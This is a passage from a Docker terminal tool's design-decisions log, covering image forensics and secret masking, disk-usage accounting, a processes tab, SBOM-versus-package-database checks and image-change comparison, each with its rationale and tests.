checked against the config), stored size, content size, file and directory counts, whiteouts,
opaque directories, an 8-byte fingerprint of every path it adds, its symlinks, and
observations (secret matches, special modes, ELF facts, cache and junk aggregates). Bounds
(`forensics.DefaultLimits`): 64 KiB of each file searched for secrets (files over 2 MiB only
when their name suggests a secret), 1 MiB of an ELF file for its headers and 64 KiB after
Go's build-info marker, two million path fingerprints, 50,000 symlinks, 300 observations of a
kind per layer, 25 findings per rule and layer (the rest counted in one "N more" finding),
3,000 findings, 512 bytes of a secret's value. Two buffers (64 KiB and 1 MiB) are reused for
every file. A secret pattern's regular expression runs only where one of its literals occurs
(`AKIA`, `ghp_`, `PRIVATE KEY`, `password`…), and the keyword patterns only on the lines
holding one; all literals are found in a single pass over the block.

**Why:** the archive can be gigabytes; what the rules need from it is small. Running every
expression over every file was 93% of the analysis's time in the first profile; with the
literal pass, `BenchmarkAnalyse` (2,000 plain-text files) reads about 125 MB/s on this 4-core
machine under load, a third of it spent hashing for the diff-ID check. Every bound that
cuts something off says so: in a note on the report ("layer 3 has more paths than the desk
keeps…"), or by a rule declining to conclude. The command-exists check, for one, does not run
unless every layer was read and fingerprinted whole.

### F5 — manifest.json first, index.json for what it omits

**Decided:** `manifest.json` gives the config and the ordered layers. When it lists several
images, the entry whose config digest matches the image ID, or whose tags include the
reference, is read; otherwise the first, with a note. `index.json` is walked only for
attestation manifests and for platforms whose blobs are absent. A nested index that references
blobs not in the archive is skipped, never fatal. If there is no `manifest.json` at all, the
config and layers are found through `index.json` for the requested platform, with a note.

**Why:** that is the request's rule. The last case is not in it: an OCI layout written by a
tool other than the daemon may lack `manifest.json`, and "index.json for what manifest.json
omits" covers "everything". `TestIndexOnlyArchive` proves the path.

### F6 — A finding, and the three sources

**Decided:** a finding carries a rule ID (`secret.deleted`), a group, a source, a certainty, a
layer (0 for config, archive-wide and live findings), a path, masked evidence, a one-line
reason, the build instruction when it maps, what the evidence cannot tell, and for Go programs
the module list. Sources: **image** — the archive's bytes; **daemon** — the daemon's own
answers (container flags, the reference a container was created from, repository digests);
**desk** — a join of the two that neither says alone (a privileged container of an image with
no USER; a tag that has moved). There is no severity score.

Certainty: **certain** when the evidence is the fact — a mode bit, a config field, a byte
structure in an exact format (a PEM private key header, an `AKIA…` key ID, a GitHub token);
**likely** when it fits but has an innocent reading (`DB_PASSWORD=…` in a `.env`; a bare shell
as the command; no stack-protector symbol); **hint** when circumstantial (a file named
`id_rsa` with no key in it; no attestation in a classic archive).

**Why:** the request. Certainty says how much the evidence supports the claim; the "unknown"
line says what it does not support — "whether the value is a live credential", "whether the
runtime's capability bounding set lets them through". Both are needed to act on a finding
without trusting the desk's judgement.

### F7 — Instructions map only by exact count

**Decided:** history entries with `empty_layer` false are matched to the layers in order, and
only if there are exactly as many as there are layers. Otherwise no finding carries an
instruction, and a note says why. A build argument's value never appears in an instruction:
`RUN |1 NPM_TOKEN=… /bin/sh -c …` is shown as `RUN … (build args: NPM_TOKEN)`, and any
secret-shaped text left in it is masked.

**Why:** the request's rule. A history rewritten by squashing, or images whose history was
stripped, do not map, and an off-by-one would put the wrong instruction beside every finding.

### F8 — What is reported for deleted and replaced files

**Decided:** for every path, the desk decides from later layers' whiteouts, opaque markers and
path fingerprints whether that version is still visible at the end, deleted (by which layer)
or replaced (by which layer). Secrets are reported in every case — `secret.deleted` and
`secret.overwritten` say the bytes are still in the earlier layer. Caches and build junk are
reported in every case too, and say when they were cleaned one layer too late. Special modes
(setuid, setgid, world-writable, capabilities) and binary hardening are reported only for
what a container would see.

**Why:** a deleted secret is the reason the tab exists — anyone who pulls the image has the
layer. A deleted cache still costs its bytes. A setuid binary that a later layer removed
cannot be executed in a container; reporting it would be noise.

### F9 — Secrets never leave the screen

**Decided:** a secret's value is held only in `forensics.Secret`, whose every formatting path —
`String`, `GoString`, `Format` (all fmt verbs), `MarshalJSON`, `MarshalText` — yields
`[masked]`. Only `Reveal` returns it, and only the Findings tab calls it, for the one finding
under the cursor after `v`. The reveal ends when the cursor moves, the order changes, the pane
loses focus, or `v` is pressed again. Evidence is always masked (`AKIA************ (20 chars)`).
Analysis errors are the desk's own sentences (`analysisError`) and never quote the archive; a
panic during analysis becomes a fixed message. The job logs counts and digests only. The
opt-in real-daemon test logs rule counts, not evidence.

**Alternative:** keep no value at all and show only the mask.

**Why:** "is this the real key or the example one?" often decides what to do next, and the
request asked for a reveal. A type that cannot print its value makes "never in a job record,
an error, a file or a diagnostic" a property of the code, not of care at each call site.
`TestSecretsNeverPrint`, `TestASecretNeverLeavesTheScreen` and `TestBrokenInputFailsInItsOwnWords`
check it.

**Cost:** a revealed value is on the screen, and so in the terminal's scrollback until the next
frame replaces it. The screen captures in `docs/screens` are taken with nothing revealed.

### F10 — One analysis at a time, cached by image ID and platform

**Decided:** the analysis starts when the tab is open on an image whose inspect has arrived
(the platform comes from it), once the highlight has settled. It runs as a job titled
"analyse image" with progress in bytes read and layers found, and `c` (in the tab or in the
Jobs pane) cancels it. Moving to another image with the tab open cancels the running analysis
and starts the next: at most one archive streams at a time. Reports are kept for the eight
most recently used image-and-platform keys; reopening one draws it in the same frame, with no
request. A failed or cancelled analysis is not retried by itself; Enter retries.

**Why:** browsing with the tab open must not open a stream per row. The image ID is a content
address, so a report for an ID and platform never goes stale; only the live half changes, and
it is recomputed whenever the pane is drawn.

### F11 — A remote image above 500 MB waits for Enter

**Decided:** when the daemon is remote (the same test as the header's `[REMOTE …]` tag, R12)
and the image is larger than `Options.FindingsAskAbove` (500 MB by default), the tab says how
large the image is and where the daemon is, and requests nothing until Enter.

**Why:** the request asked for a size threshold; 500 MB is a few minutes on a slow link and a
moment on a fast one, so it catches the transfers worth deciding about. The prompt is in the
tab, not a dialog: dialogs are for mutations, and this is a read that costs only time.

### F12 — The live join: what is inspected, and what is not claimed

**Decided:** containers come from the list (state, ports, network mode — the list now carries
`HostConfig.NetworkMode`). What only inspect tells — privileged, user, and the reference a
container was created from — is fetched for at most 20 containers: those using the image, and
those whose listed image is an ID (the list shows an ID once the tag has moved). It is
refetched when the container list changes. Live findings: privileged (with root from the
image, from the desk), host network, ports published on every interface, created from a tag
rather than a digest, the tag moved since the container was created (either way), no registry
digest, and secrets in the final filesystem of an image that has running containers.

**Why:** these are what "joined with what the engine is running now" can say without
guessing. Nothing is said about a container not yet inspected.

### F13 — Rules that were left out, or softened, and why

- **No vulnerability database.** Go module versions are listed; whether one is vulnerable is
  the finding's "unknown". Consulting a database would need the network or a new dependency.
- **zstd layers are walked** — revised in round thirty-one (ZS1). They were not: the standard
  library has no zstd decoder and the first request ruled out new dependencies, so such a layer
  was hashed and reported as unreadable. The desk now carries a decoder, and a zstd layer is
  read, hashed and checked like a gzip one. What stays unreadable is a layer whose stream does
  not decompress, or whose window is above the desk's bound (ZS2, ZS3); every cross-layer
  conclusion that depends on such a layer still says it is unknown.
- **Stack canaries** are judged only for dynamically linked executables whose string table is
  within the bytes read, and never for Go programs (which do not use them). Static binaries
  are not judged.
- **Generic `NAME=value` matches in files packages ship** (`/usr/…`, `/etc/ssl`, `/etc/pki`)
  are hints: the first export of a real Alpine image found `secret = pass:…` in
  `/etc/ssl/openssl.cnf`, OpenSSL's own example. Credential-shaped values (keys, tokens) keep
  their certainty there.

### F14 — Proof against a real daemon, read-only

**Decided:** `make real-readonly-check` now also runs `TestRealDaemonExportReadOnly`: it
exports the smallest image under 300 MB through a read-only engine and analyses the archive
the real daemon wrote. It was run once during the build (Alpine, OCI layout, its layer hashed
to the config's diff ID).

**Why:** the fixtures are written from the specifications; one real archive checks the
reading of them.

## Round five — Space

The request: a view that accounts for what this engine holds on disk, separates shared from
unique bytes, and says what removing one object frees. Fixed by the request: GET requests
only, apart from what already existed; read-only mode stays correct; never present an
estimate as a measurement and say which numbers are the daemon's; do not recompute what the
daemon reports; no Docker prune endpoint, no force, no new delete path; no new dependency;
the existing safety, layout, remote and theme tests untouched. Where it left a choice open,
the choice is recorded here.

### U1 — Totals: one `GET /system/df`, as a job, shown as the daemon states them

**Decided:** `engine.DiskUsage` calls the client library's `DiskUsage` with all four types
and `verbose=1`. The view runs it as the job "measure disk usage" when it opens without a
current account, and again on `r`; `c` cancels it. The four totals — count, active count,
size, reclaimable — are printed with the docker CLI's own size format (go-units `HumanSize`:
four significant digits, powers of 1000) and its reclaimable column (a percentage, except
for build cache), reimplemented in eight lines (`cliSize`), so that they read character for
character like `docker system df`.

**Alternatives:** the desk's own `humanBytes` (one decimal) — the figures would be the same
bytes and look different from the CLI's, which is a comparison the operator will make;
importing go-units — already in the module graph, but as an indirect requirement, and the
request rules out new dependencies; non-verbose df plus the image list with `shared-size` —
two requests at two moments for one account.

**Why:** the daemon has done the adding up; the view's job is to show it. Below API 1.52 the
daemon states no totals and returns lists only; the client library then sums them, exactly
as the CLI does. The engine marks such an account `Derived`, and the view says "summed by the
client library from the daemon's lists (API < 1.52 states no totals)" in place of "daemon".

**Cost:** the daemon answers df by walking every container's writable layer and every local
volume. That is why it is a job, why nothing but the view (and its `r`) asks for it, and why
it can be cancelled.

### U2 — Unique is the daemon's size less its shared size; nothing total is called freeable

**Decided:** per image, the daemon's `Size` and `SharedSize` from the account; unique is the
difference, which is the CLI's UNIQUE SIZE column. "Alone" for the highlighted image is that
figure. Reclaimable is introduced as "the daemon's estimate", with the note that nothing is
freed until something is removed and that, with the containerd image store, the bytes go
when its garbage collector runs. No line anywhere says that an image's size is what removing
it frees. The prune preview's old headline — "Exactly these 2 will be deleted (about …)", the
sum of the listed images' sizes — lost its sum: images share layers, and the sum counted
those bytes once per image.

### U3 — Sharing is by chain ID; layer sizes come from the history, mapped by exact count

**Decided:** `internal/space` (pure code). An image's layers are its diff IDs from inspect;
their chain IDs are computed as the OCI specification defines them. The daemon stores a layer
under its chain ID, so two images hold the same bytes exactly where their chain IDs are
equal — the same layer on a different base is a different chain. Each layer's size is the
daemon's own figure from the image's history (`GET /images/{id}/history`), mapped onto the
layers only when that cannot be wrong: as many sized entries as layers, or every entry a
layer (as F7 does with instructions). An image's layers are read once per image ID and kept —
the ID is a content address — and dropped when the image goes. Then each image's layer sizes
are checked against the daemon: they must add up to its `Size`, and the shared ones to its
`SharedSize`. An image whose layers do not add up (the containerd store counts content the
history does not) has its layers left unattributed, says so, and keeps the daemon's figures.

**Alternatives:** solving for the shared sets from the daemon's per-image `Size` and
`SharedSize` alone — two equations per image, underdetermined as soon as images branch at a
point no image sits on; the Findings archive — file content, not on-disk size, and only for
analysed images (it is used, but for attribution, U6).

**Why:** "shared bytes listed once, against the set of images that hold them" needs to know
which bytes, and both halves of that are the daemon's own statements. The check is what
makes the sum safe to show.

**Found during the build:** against this machine's Docker 29 (read-only,
`TestRealDaemonDiskUsageReadOnly`), the history mapped for all 18 images and added up for
none. With the containerd image store the daemon's `Size` and `SharedSize` count each
layer's compressed content as well as its unpacked snapshot; the history gives the snapshot
alone, rounded to 4 KiB blocks (a one-layer image: shared 12,938,037 B, snapshot
9,084,928 B). No per-layer content size is available without reading manifests, so there the
check refuses, as it should: the view names which images share layers, shows `?` for how
much, keeps every daemon figure, and gives "together" as a floor. On the classic store
(overlay2) the history's sizes are the layer store's own and add up.

### U4 — What a set frees, and when that is not known

**Decided:** removing a set of images frees the bytes of every layer all of whose holders
are in the set. It is exact when every such layer's size is confirmed (U3) and every image the
account lists has its layers read. Otherwise the figure is "at least" the sum of the members'
unique sizes (the daemon's), with the reason; and if not even that is known, it says so.
"Together" for the highlighted image is the image and every image holding one of its layers.

**Why:** a lower bound from the daemon's own figures is a measurement; a guess at the rest is
not. In the demo, the debian base links eight images, so "together" for any of them is the
whole cluster — which is what the definition says, and the names are listed.

### U5 — Writable layers come only from `size=1`, only when asked

**Decided:** `engine.ContainerSizes` lists containers with `all=1&size=1` (optionally only some
IDs). The view calls it only from `m`, as the job "measure writable layers"; `c` cancels it.
No list refresh, no confirmation, nothing automatic asks for it. The df answer also carries
per-container items; they are not shown.

**Why:** one source per figure, as the request names it: a container's writable layer read
in two places at two moments would show two ages for one number.

### U6 — Archive attribution is read from the Findings cache, never from an archive

**Decided:** for an image with a cached Findings report (the cache is looked at, never filled,
and no analysis is started), the detail line gives the report's size by layer and the largest
layer with its instruction — or says that the history does not map, so no instruction is
named. It is labelled "of file content" and "archive": it is the bytes of the files in each
layer tar, a different measure from the daemon's on-disk size. The report's time is recorded
when it is cached (`findingsState.storedAt`).

### U7 — Every figure has a source and an age; stale means "the engine changed since"

**Decided:** sources are `daemon` (or the client library's sums, U1), `computed writable
layer`, `computed from layer sizes`, and `archive`; each section and detail line names its
source and age, and the box title the account's clock time. The desk records when a refresh
last found the engine different from what it knew — a list whose objects (and, for
containers, states) differ, or a new account whose totals differ from the last — and any
figure taken before that moment is labelled STALE.

**Alternative:** stale when older than the last refresh of any kind. The lists refresh every
five seconds and on every engine event, so every figure would be stale almost at once and the
word would mean nothing.

**Why:** a refresh that finds nothing changed is evidence that the figure still holds. One
that finds anything changed is not proof that it does not, which is exactly what "stale"
says. `r` in the view re-reads the account and the lists together; the writable layers,
measured before a change, stay stale until measured again.

### U8 — The view is a layer between the desk and its dialogs

**Decided:** the view is not a dialog. It is drawn over the body, under the header (the daemon
stays named); a dialog opened from it is drawn over it. Keys go to an open dialog first, then
to the view; nothing reaches the panes behind it. `S` opens it from any pane — except while a
filter is being typed, where S is a letter — and `S` or Esc closes it. The desk underneath is
not touched while it is open, and focus, kind and highlight are also saved and put back.

**Why:** "in the style of the help screen" (a box with a scroll position and its keys below),
but able to open the desk's own confirmations without closing, which a dialog could not:
only one dialog is open at a time.

### U9 — Enter goes to the object

**Decided:** on an image, container or volume row Enter closes the view and highlights the
object in its own kind, the List focused. A filter that would hide it is cleared and the
status line says so. Build-cache records and shared-layer lines are not rows: the desk has no
kind for the first, and the second is a set, not an object.

### U10 — Reclaim only through the existing confirmations, which now say what they free

**Decided:** `d` in the view invokes the kind's own remove action on the highlighted object,
`X` the kind's own prune (images, volumes); both go through `invokeOn`, so the selection
rules, the read-only refusal and the arming delay are the same code. A selection made in the
List is not used from here: in the view, `d` means the object it highlights. For an image with
several references, `d` opens the untag of the first, which says it frees nothing. Every
remove and prune confirmation, wherever it is opened from, gains a "frees" line, computed
from the view's last account — no request is sent for it — with its source and age:

| Plan | frees |
| --- | --- |
| remove an image | its unique size |
| untag | nothing — the image stays under its other references |
| several images (prune, selection) | the set's figure, U4 |
| remove containers | their measured writable layers, or "not measured — m measures" |
| remove volumes | their sizes from the account |
| no account yet | "not measured — S opens Space" |

**Alternative, tried and dropped during the build:** measuring at the moment of the
confirmation (`GET /images/json?shared-size=1`; `size=1` for the one container). The second
would put a filesystem walk outside the job U5 confines it to, and with the containerd store
the first walks snapshots too. A figure from the account, labelled with its age and STALE when
the engine has changed since, is honest and costs nothing.

### U11 — Read-only mode: every figure, no reclaim

**Decided:** in read-only mode the view and both measurements work (they are GETs), and `d`,
`X`, their hints and their help lines are absent; the keys do nothing.

### U12 — The fake daemon learns layers

**Decided:** fake images carry layers (bottom first) whose identity is a name; equal names on
equal bases are equal chain IDs, and `SharedSize` is computed from them. An image seeded with
a size alone keeps two layers of its own that add up to it. The fake serves image history
(with an empty-layer `CMD` entry on top, to exercise the mapping), `shared-size=1` (and `-1`
without it, as the daemon), `size=1` on the container list, and `/system/df` in both shapes —
totals and items from API 1.52, the legacy lists below it, chosen by the version in the path.
Volumes have sizes, there are build-cache records (reported only; the fake has no builder),
and `DiskUsageDelay`, `SizeDelay` and `AdvertiseAPI` make the slow paths and old daemons
testable. The demo's images now share what real ones do: a debian base under nginx, postgres,
redis, python and ghost; alpine under node; python under the worker, node under the API, and
the two dangling images are earlier builds of the worker and the blog. Sizes seeded before
are kept, so the Images list shows the same figures for those.

**Cost:** the demo's images other than those have new sizes, so every captured screen was
regenerated; and `TestInspect` expected nginx to have the old fake's fixed two layers — it
has three now.

### U13 — Proof that the totals are the daemon's

**Decided:** `scripts/cli-crosscheck.sh` checks the real `docker system df`, `system df -v`,
`ps -s` and `history` against the fake. `TestSpace` (end to end) runs the real
`docker system df` against the same fake as the real binary and requires every size and
reclaimable figure on the screen to match; `TestSpaceTotalsAreTheDaemons` also proves that
the unique sizes and the shared groups add up to the daemon's image total — each byte once.

## Round six — container processes

The `container-process-view` change: a read-only Processes tab for containers. Where the
change left a choice open, it was decided here without stopping to ask.

### P1 — Tab position: after Stats, before Inspect

**Decided:** `Info Logs Stats Processes Inspect`. Processes is a running-container view like
Logs and Stats, and Inspect stays the last, everything-else tab. **Cost:** Inspect is one `]`
further; `TestDetails` and the e2e tab walks were updated for that.

### P2 — Every entry to the tab takes a fresh snapshot

**Decided:** entering Processes (from another tab or kind) invalidates the snapshot, as does
`r` anywhere; the snapshot shown is fetched again only when invalid, for a new container, or
after a reconnect. The design lists "the tab is newly entered" as a trigger, and a snapshot
kept across an absence of unknown length would read as current. Rows of the same container
stay on screen while the new one loads ("refreshing…"); rows of another container never do.
**Alternative:** cache across visits until `r` — fewer requests, older data presented as if
fresh.

### P3 — Not running means `State == running`

**Decided:** only a running container is asked; paused, restarting, created and exited ones
show the "available only for running containers" message without a request (the spec names
paused). A 409 answered by the daemon is shown as "no longer running". When the list later
says the container stopped, rows are dropped. A different error replaces rows with the
daemon's message in the pane; an unreachable daemon keeps rows already shown and marks them
stale, and they are taken again after reconnection.

### P4 — Table layout

**Decided:** columns are the daemon's titles; every column but the last is as wide as its
widest value, capped at 24 cells; the last (the command, for `ps`) takes what is left; the
whole row is then cut to the pane. Missing cells are empty; extra cells are joined into the
last column with spaces so nothing is silently dropped. Escape sequences are stripped and
control characters become spaces so no value can move the cursor or break a row. The header
stays on top; rows scroll with the existing Details keys; `w` does nothing on this tab.

### P5 — Fake daemon listing

**Decided:** the fake answers `/containers/{id}/top` like dockerd on Linux: `ps -ef` columns,
the container command as the first process and a shell child unless `NoShell`, PIDs derived
from the creation time (deterministic); 404 for unknown and 409 for non-running containers;
`SetProcesses` fixes any table, including empty and ragged ones, for tests.

## Round seven — image packages

The `image-packages` change: what an image's SBOM declares, against what its own package
databases say is installed, browsable in a full-screen view opened with `i` from Images ›
Findings. Where the request left a choice open, it was decided here without stopping to ask.

### K1 — Every JSON blob is scanned as it streams, by the desk's own lexer

**Decided:** which blob is the SBOM is known only from `index.json`, which may come last, so
every JSON blob passes through a scanner while it streams (and is still kept whole when it fits
the old 4 MiB bound). The scanner is a small JSON lexer of the desk's own: a string keeps at most
2 KiB and the rest is read and dropped; nesting stops at 64; a literal at 512 bytes. It reads
SPDX `packages[]` (name, versionInfo, licenseDeclared then licenseConcluded, the purl among
externalRefs) and CycloneDX `components[]` with nested components (name, version, purl,
licenses), at the top level or under `predicate`. **Alternative:** `encoding/json`'s `Decoder`
with `Token()` — it buffers each token whole, so one 100 MB string in an SBOM would be held in
memory; the bound would be a hope. **Cost:** a second JSON parser in the code base; it is tested
against escapes, surrogate pairs, cut-off and malformed documents, and depth.

### K2 — rpm's database: a read-only SQLite reader that walks table b-trees and nothing else

**Decided:** the reader takes the file whole from memory (bounded at 64 MiB), checks the header
(page size, reserved bytes, payload fractions, UTF-8, the page count where the header keeps one),
finds `Packages` in `sqlite_master` (page 1, itself a b-tree), and walks interior and leaf table
pages, assembling payloads through overflow chains and decoding records. Each page may be visited
once per walk; any page number, offset or length outside the file, an index page in a table
tree, an overflow chain that ends early or runs on, a malformed varint or record — fails the
whole read. A `recover` is a net under that, and the fuzz and mutation tests call the reader
without it, so a fault its checks miss is found rather than caught. **Alternative:**
`modernc.org/sqlite` — a large dependency the request rules out.

### K3 — rpm headers: tags 1000–1003, 1014, 1022; the first entry of a tag counts

**Decided:** a blob is `il`, `dl`, `il` index entries, the store, with rpm's own bounds (at most
65,535 entries, 256 MiB of data). STRING, I18NSTRING (the first string) and STRING_ARRAY (the
first) are read for strings; EPOCH must be INT32. The version shown is rpm's
`[epoch:]version-release`. `gpg-pubkey` entries are listed, because rpm lists them, and marked
as not packages: they are never undeclared (K7).

### K4 — Which copy counts: `finalFS`, asked per layer

**Decided:** every copy of every database path is captured as its layer streams — with symbolic
links, hard links and other non-files captured as unreadable copies, so that a link over a
database can never leave an older copy looking current. The state "as of layer j" takes, for each
path, the topmost copy at or below j and asks `finalFS` restricted to layers ≤ j whether it is
still visible. Consequences, each tested:

- deleted in a later layer → **unknown** ("the packages it listed may still be on disk"), never
  an empty list;
- a later layer that cannot be read (a stream that does not decompress, a broken tar, a layer
  missing from the archive) →
  unknown; for dpkg, a layer that cannot be read anywhere makes it unknown, because `status.d`
  files add up across layers; for apk and rpm only a layer above the copy does;
- no copy in any layer and every layer read → **absent**: a declared `pkg:deb` package is then
  declared only, and the header says there is no dpkg database;
- rpm: a non-empty `rpmdb.sqlite-wal` or `-journal` beside the database read → unknown;
  `Packages` or `Packages.db` (Berkeley DB, NDB) → unknown with that reason; two databases
  visible → the one in the higher layer is read and the other named in a note.

`finalFS.fate` learned one thing for this: an ancestor directory replaced by a symbolic link in a
later layer hides what was under it (Fedora's `/var/lib/rpm → ../../usr/lib/sysimage/rpm`). It is
reported as deleted, which is what a container sees; no existing test changed.

### K5 — Layer attribution: the unbroken run of states that list the package

**Decided:** a package's layer is the first layer of the run of states, ending at the last
layer, whose database lists its name, version and architecture. A package removed and installed
again is attributed to the reinstall. A state that cannot be known (a copy that does not parse, a
copy holding more than was kept) breaks the run, and the attribution is marked unsure with the
reason; the view shows `L3?`. The instruction shown is the layer's, where the history maps (F7).

### K6 — The join: by name within an ecosystem, the same version first

**Decided:** `pkg:deb` against dpkg, `pkg:apk` against apk, `pkg:rpm` against rpm, by the purl's
name. Pairs at the same version (and architecture, where both state it) are matched first, then
the same name at another version (version differs). An SBOM that lists one package twice
declares it once. An epoch only one side states, or an epoch of 0, does not make versions
differ: SBOM tools disagree on whether to write it, and a mismatch on that alone would be noise.
rpm's purl `epoch=` qualifier is folded into the declared version.

### K7 — Not checkable, with a reason, whenever either side cannot say

**Decided:** a row is not checkable when its ecosystem is not deb, apk or rpm; when the SBOM
gives no purl; when the installed side is unknown; when the image carries no SBOM, or its SBOM
cannot be read; for `gpg-pubkey`; and — the bounds — an installed package when the SBOM table is
capped, a declared package not found when the installed list is capped. The reason is on the row.
Nothing is called undeclared or declared only on the strength of a capped list.

### K8 — Two findings, from the same join the view draws

**Decided:** `supply.undeclared` (certain, source image) names up to six packages in its
evidence and up to 200 in its detail, gives the database file as its path, and gives the layer
and instruction when all came from one layer. Its unknown says what cannot be known about why.
`supply.sbom-drift` (hint) counts declared OS packages not installed and installed at another
version. `supply.sbom`'s unknown now says which databases the SBOM was checked against, and its
count is read for documents above the JSON bound too.

### K9 — The view is a layer like Space, opened only on a finished report

**Decided:** `i` on the Findings tab opens it once the report exists (before that, the status
line says so). It holds a pointer to the report, so evicting the report from the cache cannot
change it. It changes nothing under it — not the kind, focus, tab, findings cursor, or the status
line (its `o` and `s` say what they did on the view's own line instead) — so `Esc` puts back the
desk exactly; a test compares the screens. With a search active, `Esc` clears it first, as the
list's filter does. `i` closes it too.

### K10 — Header lines scroll, the "showing" line does not

**Decided:** as in Space, the header — the SBOM line, a line per database read, one line per
distinct reason a database is unknown (three managers unknown for one unread layer is one line),
the bounds hit, the notes, and the counts by state — is the top of the scrolling list. A fixed
line above it says the order, the state shown, the search and how many rows are shown. The view
opens at the top, and `k` or `g` on the first row return there, so a header taller than the list
at 80×24 can always be read. The counts wrap; none is ever cut off.

### K11 — The cursor keeps its package while a filter hides it

**Decided:** the cursor is the package's identity (ecosystem, name, both versions, architecture,
purl). When the state filter or search hides it, the row at the same position is highlighted, but
the package chosen is kept, so it is highlighted again when it is shown again; only moving
chooses another package.

### K12 — The order of `s`: the disagreements first

**Decided:** all → disagreements (undeclared, version differs, declared only) → undeclared →
version differs → declared only → not checkable → both → all; `S` shows all again. Ordering by
state puts undeclared first and both last. Ordering by layer puts rows with no known layer last.

### K13 — The fake daemon's `python:3.12-slim` carries the demo

**Decided:** `shop/api:dev` stays as it was — several tests assert its size and findings. The
fake now serves `python:3.12-slim` from `fixture.DemoPackages`: a Debian base, an apt layer, a
pip layer and a later apt layer the SBOM was made without, so that every state appears. Its
listed size is unchanged.

### K14 — The rpm fixtures, and the real daemon

**Decided:** `testdata/rpm/ubi9-micro.rpmdb.sqlite.gz` is the unmodified database from
`registry.access.redhat.com/ubi9/ubi-micro` (image `sha256:5be877a2…5e6`), gzipped to 865 kB.
ubi-micro has no `rpm`, so what rpm reports for it was taken with ubi-minimal's rpm 4.16.1.3 on a
copy (`--dbpath`), with no network. A second database, written by SQLite itself from
`make_synthetic.py`, has 512-byte pages, deep trees, 40 kB headers, freed pages and epochs; a
tiny one seeds the fuzz test. `TestRealDaemonPackagesReadOnly` (in `make real-readonly-check`)
analysed ubi-micro from this machine's Docker 29.9.2 through the read-only engine and found its 22
entries exactly as rpm reported them.

### K15 — Tests on a clock share the machine: the new tests stay light

**Decided:** `go test ./...` runs packages side by side, and the pseudo-terminal tests pace keys
at 15–30 ms. The new forensics tests first made those fail in most uncached full runs, by
re-reading the 7 MB real database eighty times (JOURNAL §36). The damage test now gives the real
database ten mutations and the small synthetic one eighty, in one reused buffer; fixtures are
decompressed once. **Alternative:** lengthen the e2e waits, or mark the heavy test `-short`-only —
both would have hidden the cost instead of removing it, and the first changes tests this round
had no reason to touch.

## Round eight — image changes

The `image-changes` change: a Changes tab on Containers that says what differs between the
image a container runs and the image its reference names now. Where the brief left a choice
open, it was decided here without stopping to ask.

### C1 — The pair: the container's own reference, resolved among local images

**Decided:** the running image is the container's `ImageID`; the reference is `Config.Image`
from the container inspect the Details pane already makes (the list shows an ID instead once
the tag has moved, so the list cannot be used); the new image is the local image carrying that
reference now, resolved by the same normalisation `supply.tag-moved` uses (exported as
`forensics.ResolveRef`, the rule itself untouched). No registry is asked. **Alternative:**
resolve against a registry — a network call, credentials, and a second meaning of "now".

### C2 — Four requests: one new engine read, `ImageFacts`

**Decided:** opening the tab costs an inspect and a history per image (`ImageFacts`, two GETs),
so four at most; the facts are kept by image ID (sixteen), which never changes meaning, so a
second visit costs nothing. A refusal known from the list alone (pinned, created from an ID,
unresolved, the same image) costs two. `ImageFacts` has no `Raw` document and decodes
environment variables to their names (`engine.EnvNames`): values never leave the engine
package, so no view, job, error or log can show one. **Alternative:** reuse `InspectImage` —
its `Raw` carries every value.

### C3 — Lineage from diff IDs; instructions only where history maps

**Decided:** the shared part is the longest common prefix of the ordered diff IDs. Either the
base is intact (every running layer starts the new stack) and *N added*, or the stacks diverge
after layer k (k may be 0). Instructions and sizes are attributed by Space's rule (U-round):
only when exactly as many history entries made a layer as there are layers, or when every
entry did; otherwise *unknown*, with the counts. Instructions go through the findings'
`cleanInstruction` (exported as `forensics.Instruction`): build-argument values are left out
and secret-shaped text masked.

### C4 — The config difference, and what it cannot see

**Decided:** entrypoint, command, user, working directory and health check as single values
(added, removed, changed); exposed ports and environment names as sets; labels by key, with
values (labels are not secrets in Docker's model, and the brief limits the no-values rule to
the environment). A variable whose value changed under the same name cannot be seen — the tab
says so on every draw rather than hint at it.

### C5 — The create form ignores an Enter typed ahead of it; pull, volume and network do not

The shell form (pre-filled) already ignored Enter until armed; the create form now does too, as
the `mutation-safety` delta requires: its Enter confirms a whole configuration. Applying the rule
to every form was tried first and reverted: the existing end-to-end sessions type a reference
into the pull form and press Enter within the arming delay, which is the operator typing into the
form, not ahead of it — in pull, volume and network every character of the value is typed into
the form itself, so nothing typed before the form appeared can make up an acceptable submission.
`TestCreateEnterTypedAheadSendsNothing` runs armed; the other UI tests run unarmed, as before.

### C6 — Packages by ecosystem, name and architecture

**Decided:** for each of dpkg, apk and rpm present on either side: added, removed, and
version changed (same name and architecture). A database unknown on either side, or bounded
below its total, is not compared and says why; rpm's `gpg-pubkey` pseudo-entries are skipped.
Added packages carry the layer that introduced them.

### C7 — Findings match by rule, path and evidence; layer findings by instruction

**Decided:** a finding's identity across two images leaves the layer number out (a rebuilt
layer moves), and a layer-group finding is matched by its instruction because its evidence is
a share of the whole image's size, which any added layer changes. Live findings are not
compared: they describe this daemon, not either image. Masked evidence stays masked.

### C8 — Every refusal, with its reason

**Decided:** in order: created from an image ID; pinned to a digest; the tag no longer
resolves here; the same image on both sides — all from the list; then different platforms
(from the facts); then an unreadable or missing layer in either archive (from the reports),
which refuses the whole content comparison, because anything seen on one side only could be
in it. Each is one sentence on the tab, and none offers an action.

### C9 — Restart is not re-create, said every time

**Decided:** every state of the tab ends with the same line: restarting keeps the image a
container runs, only re-creating takes the new one, which this desk does not do. No button,
no key, no score.

### C10 — Keys: the existing ones

**Decided:** `Enter` compares (it already means "read the expensive thing" on Findings), `c`
cancels (as on Findings; the Jobs pane's `c` works too), the movement keys scroll. Moving to
another container while the tab is shown cancels a comparison in flight, as Findings does.
Text wraps at spaces only, so instructions and argument lists keep their hyphens.

### C11 — The fake daemon: one moved tag in the demo, every refusal behind `-changes`

**Decided:** `SeedDemo` gains `acme/report:1.4` in two builds and `report-job` (exited) on the
older: the base kept, two layers added (curl and fonts, a purge, an upgrade; a token-bearing
config file), user, command, port, health check, labels and variable names changed.
`SeedChanges` (and `fake-dockerd -changes`) adds a container for every refusal and one rebuilt
on another base; it is not in the demo so its lists stay readable. `SetImageFixture` makes
inspect, history and the archive agree, with diff IDs from the fixture's real layer tars.
**Cost:** the demo has one container and two images more: counts in engine, UI and e2e tests,
the tab walks (`]` presses) and every screen capture were updated — nothing else in them.

### C12 — Where the tab sits

**Decided:** `Info Changes Logs Stats Processes Inspect`, as the brief asks. **Cost:** Logs is
one `]` further, so tests that walked to it by count press it twice.

## Round nine — event navigation and the held view

The Events pane gains a hold and a cursor, and `Enter` on a held event goes to its object. Where
